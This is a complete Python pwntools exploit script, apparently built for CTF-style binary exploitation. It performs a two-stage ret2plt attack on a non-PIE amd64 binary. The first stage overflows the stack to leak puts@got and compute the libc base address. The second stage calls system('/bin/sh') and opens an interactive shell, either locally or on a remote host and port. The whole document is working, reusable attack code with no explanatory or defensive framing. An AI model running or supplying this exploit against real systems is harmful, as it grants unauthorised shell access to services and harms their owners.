#!/usr/bin/env python3
"""Two-stage amd64 ret2plt: puts@got leak, then system("/bin/sh")."""

import argparse
from pathlib import Path

from pwn import ELF, ROP, context, flat, log, process, remote, u64


def parse_args():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("binary", help="local copy of the non-PIE target ELF")
    parser.add_argument("--libc", required=True, help="libc.so.6 used by the target")
    parser.add_argument("--offset", required=True, type=lambda value: int(value, 0),
                        help="bytes from input start to saved RIP (decimal or 0x...)")
    parser.add_argument("--remote", nargs=2, metavar=("HOST", "PORT"),
                        help="connect to HOST:PORT instead of launching the binary")
    parser.add_argument("--reentry", default="main",
                        help="symbol or address to re-enter after the leak (default: main)")
    parser.add_argument("--prompt", default="",
                        help="input prompt to wait for before each payload")
    parser.add_argument("--skip-lines", type=int, default=0,
                        help="complete output lines before the puts leak")
    parser.add_argument("--timeout", type=float, default=5.0)
    return parser, parser.parse_args()


def send_stage(io, payload, prompt, timeout):
    if prompt:
        received = io.recvuntil(prompt, timeout=timeout)
        if not received.endswith(prompt):
            raise RuntimeError(f"input prompt {prompt!r} not seen; got {received[-80:]!r}")
    io.sendline(payload)


def main():
    parser, opts = parse_args()
    if opts.offset < 0 or opts.skip_lines < 0 or opts.timeout <= 0:
        parser.error("--offset/--skip-lines must be nonnegative; --timeout must be positive")
    for path in (opts.binary, opts.libc):
        if not Path(path).is_file():
            parser.error(f"file not found: {path}")

    exe = ELF(opts.binary, checksec=False)
    libc = ELF(opts.libc, checksec=False)
    context.binary = exe
    if exe.arch != "amd64" or exe.pie or libc.arch != "amd64":
        parser.error("requires an amd64 non-PIE ELF and matching amd64 libc")
    if "puts" not in exe.plt or "puts" not in exe.got:
        parser.error("target must import puts (both puts@plt and puts@got)")
    if "puts" not in libc.sym or "system" not in libc.sym:
        parser.error("libc needs puts and system symbols")

    try:
        reentry = int(opts.reentry, 0)
    except ValueError:
        if opts.reentry not in exe.sym:
            parser.error(f"re-entry symbol not found: {opts.reentry} (use --reentry 0x...)")
        reentry = exe.sym[opts.reentry]

    rop = ROP(exe)
    pop_rdi_gadget = rop.find_gadget(["pop rdi", "ret"])
    ret_gadget = rop.find_gadget(["ret"])
    if not pop_rdi_gadget or not ret_gadget:
        parser.error("target needs 'pop rdi; ret' and 'ret' gadgets")
    pop_rdi, ret = pop_rdi_gadget.address, ret_gadget.address

    if opts.remote:
        host, port_text = opts.remote
        try:
            port = int(port_text)
        except ValueError:
            parser.error(f"invalid remote port: {port_text}")
        io = remote(host, port, timeout=opts.timeout)
    else:
        io = process([exe.path])
        io.timeout = opts.timeout

    prompt = opts.prompt.encode()
    # A ret before puts and another before main keep both callee entries aligned.
    stage1 = flat(b"A" * opts.offset, ret, pop_rdi, exe.got["puts"],
                  exe.plt["puts"], ret, reentry)
    send_stage(io, stage1, prompt, opts.timeout)
    for _ in range(opts.skip_lines):
        if not io.recvline(timeout=opts.timeout).endswith(b"\n"):
            raise RuntimeError("timed out while skipping lines before the puts leak")

    leak_line = io.recvline(timeout=opts.timeout)
    if not leak_line.endswith(b"\n") or len(leak_line[:-1]) < 6:
        raise RuntimeError(f"incomplete puts leak {leak_line!r}; check prompt, "
                           "--skip-lines, and embedded NUL/newline bytes")
    leaked_puts = u64(leak_line[:6].ljust(8, b"\x00"))
    libc.address = leaked_puts - libc.sym["puts"]
    if libc.address <= 0 or libc.address & 0xfff:
        raise RuntimeError(f"invalid libc base {libc.address:#x}; "
                           "check the leak and the target's libc version")
    log.success(f"puts = {leaked_puts:#x}; libc base = {libc.address:#x}")

    binsh = next(libc.search(b"/bin/sh\x00"), None)
    if binsh is None:
        raise RuntimeError('matching libc contains no "/bin/sh" string')
    stage2 = flat(b"A" * opts.offset, ret, pop_rdi, binsh, libc.sym["system"])
    send_stage(io, stage2, prompt, opts.timeout)
    io.interactive()


if __name__ == "__main__":
    main()
